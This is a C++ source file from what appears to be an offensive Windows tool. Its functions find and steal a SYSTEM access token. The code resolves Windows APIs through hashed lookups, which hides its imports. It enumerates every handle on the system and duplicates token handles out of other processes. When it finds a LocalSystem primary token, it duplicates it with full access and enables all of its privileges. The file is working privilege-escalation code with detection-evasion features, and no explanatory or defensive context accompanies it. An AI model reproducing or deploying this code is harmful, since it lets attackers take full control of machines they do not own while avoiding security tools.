#include "pch.h"
#include "system_token.h"
#include "nt_defs.h"
#include "token_utils.h"
#include <vector>
#include <iostream>

#include "api_resolver.h"

bool IsSystemToken(HANDLE hToken) {
    const auto getTokenInformation =
        rpc::api::Resolve<decltype(&GetTokenInformation)>(
            rpc::api::H_GetTokenInformation);
    const auto isWellKnownSid =
        rpc::api::Resolve<decltype(&IsWellKnownSid)>(
            rpc::api::H_IsWellKnownSid);
    if (getTokenInformation == nullptr || isWellKnownSid == nullptr) {
        return false;
    }

    UCHAR buffer[1024];
    DWORD len = 0;
    if (!getTokenInformation(hToken, TokenUser, buffer, sizeof(buffer), &len)) {
        return false;
    }
    PTOKEN_USER user = (PTOKEN_USER)buffer;
    return isWellKnownSid(user->User.Sid, WinLocalSystemSid);
}

HANDLE GetSystemTokenViaBruteForce() {
    const auto pNtQuerySystemInformation =
        rpc::api::Resolve<P_NT_QUERY_SYSTEM_INFO>(
            rpc::api::H_NtQuerySystemInformation);
    const auto openProcessToken =
        rpc::api::Resolve<decltype(&OpenProcessToken)>(
            rpc::api::H_OpenProcessToken);
    const auto getCurrentProcess =
        rpc::api::Resolve<decltype(&GetCurrentProcess)>(
            rpc::api::H_GetCurrentProcess);
    const auto getCurrentProcessId =
        rpc::api::Resolve<decltype(&GetCurrentProcessId)>(
            rpc::api::H_GetCurrentProcessId);
    const auto openProcess =
        rpc::api::Resolve<decltype(&OpenProcess)>(rpc::api::H_OpenProcess);
    const auto duplicateHandle =
        rpc::api::Resolve<decltype(&DuplicateHandle)>(
            rpc::api::H_DuplicateHandle);
    const auto duplicateTokenEx =
        rpc::api::Resolve<decltype(&DuplicateTokenEx)>(
            rpc::api::H_DuplicateTokenEx);
    const auto getTokenInformation =
        rpc::api::Resolve<decltype(&GetTokenInformation)>(
            rpc::api::H_GetTokenInformation);
    const auto closeHandle =
        rpc::api::Resolve<decltype(&CloseHandle)>(rpc::api::H_CloseHandle);
    if (!pNtQuerySystemInformation) return NULL;
    if (openProcessToken == nullptr ||
        getCurrentProcess == nullptr ||
        getCurrentProcessId == nullptr ||
        openProcess == nullptr ||
        duplicateHandle == nullptr ||
        duplicateTokenEx == nullptr ||
        getTokenInformation == nullptr ||
        closeHandle == nullptr) {
        return NULL;
    }

    // 1. Get our own token handle's ObjectTypeIndex to filter system handles safely.
    HANDLE hMyToken = NULL;
    UCHAR tokenTypeIndex = 0xFF;
    bool hasTypeIndex = false;
    if (openProcessToken(getCurrentProcess(), TOKEN_QUERY, &hMyToken)) {
        // We will locate it in the handles list.
    }

    ULONG bufferSize = 0x20000;
    std::vector<BYTE> handleInfoBuffer(bufferSize);
    NTSTATUS status;

    while ((status = pNtQuerySystemInformation(
        SystemHandleInformation,
        handleInfoBuffer.data(),
        bufferSize,
        &bufferSize)) == STATUS_INFO_LENGTH_MISMATCH) {
        handleInfoBuffer.resize(bufferSize);
    }

    if (status != 0) {
        if (hMyToken) closeHandle(hMyToken);
        return NULL;
    }

    PSYSTEM_HANDLE_INFORMATION handleInfo = (PSYSTEM_HANDLE_INFORMATION)handleInfoBuffer.data();
    DWORD myPid = getCurrentProcessId();

    // Find the ObjectTypeIndex for Token objects.
    if (hMyToken) {
        for (ULONG i = 0; i < handleInfo->NumberOfHandles; i++) {
            const SYSTEM_HANDLE_TABLE_ENTRY_INFO& entry = handleInfo->Handles[i];
            if (entry.UniqueProcessId == myPid && (HANDLE)(uintptr_t)entry.HandleValue == hMyToken) {
                tokenTypeIndex = entry.ObjectTypeIndex;
                hasTypeIndex = true;
                break;
            }
        }
        closeHandle(hMyToken);
    }

    HANDLE hBestToken = NULL;

    // Loop through all handles and duplicate ONLY Token handles from other processes.
    for (ULONG i = 0; i < handleInfo->NumberOfHandles; i++) {
        const SYSTEM_HANDLE_TABLE_ENTRY_INFO& entry = handleInfo->Handles[i];
        if (entry.UniqueProcessId == myPid) continue;

        // Skip non-Token handles using the pre-acquired index.
        if (hasTypeIndex && entry.ObjectTypeIndex != tokenTypeIndex) {
            continue;
        }

        HANDLE hSourceProcess = openProcess(PROCESS_DUP_HANDLE, FALSE, entry.UniqueProcessId);
        if (!hSourceProcess) continue;

        HANDLE hDupHandle = NULL;
        if (!duplicateHandle(
            hSourceProcess,
            (HANDLE)(uintptr_t)entry.HandleValue,
            getCurrentProcess(),
            &hDupHandle,
            0,
            FALSE,
            DUPLICATE_SAME_ACCESS)) {
            closeHandle(hSourceProcess);
            continue;
        }

        if (!IsSystemToken(hDupHandle)) {
            closeHandle(hDupHandle);
            closeHandle(hSourceProcess);
            continue;
        }

        TOKEN_STATISTICS stats;
        DWORD len;
        if (!getTokenInformation(
            hDupHandle,
            TokenStatistics,
            &stats,
            sizeof(stats),
            &len) ||
            stats.TokenType != TokenPrimary) {
            closeHandle(hDupHandle);
            closeHandle(hSourceProcess);
            continue;
        }

        duplicateTokenEx(
            hDupHandle,
            TOKEN_ALL_ACCESS,
            NULL,
            SecurityImpersonation,
            TokenPrimary,
            &hBestToken);

        if (hBestToken) {
            EnableAllPrivilegesForToken(hBestToken);
        }

        closeHandle(hDupHandle);
        closeHandle(hSourceProcess);

        if (hBestToken) {
            break; // Found the SYSTEM token
        }
    }

    return hBestToken;
}
